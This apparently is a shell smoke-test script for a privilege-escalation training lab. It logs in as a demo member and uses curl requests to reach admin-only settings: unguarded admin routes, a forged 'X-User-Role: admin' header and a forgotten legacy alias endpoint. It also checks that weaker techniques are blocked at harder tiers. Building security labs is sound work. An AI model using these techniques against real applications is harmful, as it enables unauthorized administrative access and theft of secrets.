# Smoke test for lab 11 — Vertical Privilege Escalation. Sourced by labs/smoke-test.sh.
#
# The exploit is broken function-level authorization: invoke an admin-only endpoint as a
# low-privileged member. The flag is the org integration master key returned by the admin
# settings endpoints; the learner only holds the throwaway `demo` / `demo123` MEMBER
# account. Each tier is solved by a progressively subtler technique; low/medium/high must
# capture the flag, impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low technique (plain authed member, no forged role) must 403.
#   high:   the medium technique (forged X-User-Role header) must 403 (session role wins).
SMOKE_NEG="medium high"

JAR="/tmp/zaplab11_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

# Log in as the throwaway demo member; store the session cookie in $JAR.
_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)
      # No role check at all — a logged-in member reaches the admin settings directly.
      curl -s -b "$JAR" "$B/api/admin/settings" | _flag ;;
    medium)
      # The backend trusts the gateway role header — forge it.
      curl -s -b "$JAR" -H 'X-User-Role: admin' "$B/api/admin/settings" | _flag ;;
    high|impossible)
      # /api/admin/* is session-checked now → hit the forgotten legacy alias.
      curl -s -b "$JAR" "$B/api/internal/settings" | _flag ;;
  esac
}

smoke_block() { # base_url level  — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium)
      # low technique: authed member, no forged role → 403, no flag.
      curl -s -b "$JAR" "$B/api/admin/settings" | _flag ;;
    high)
      # medium technique: forged role header on the guarded route → session wins → 403.
      curl -s -b "$JAR" -H 'X-User-Role: admin' "$B/api/admin/settings" | _flag ;;
  esac
}
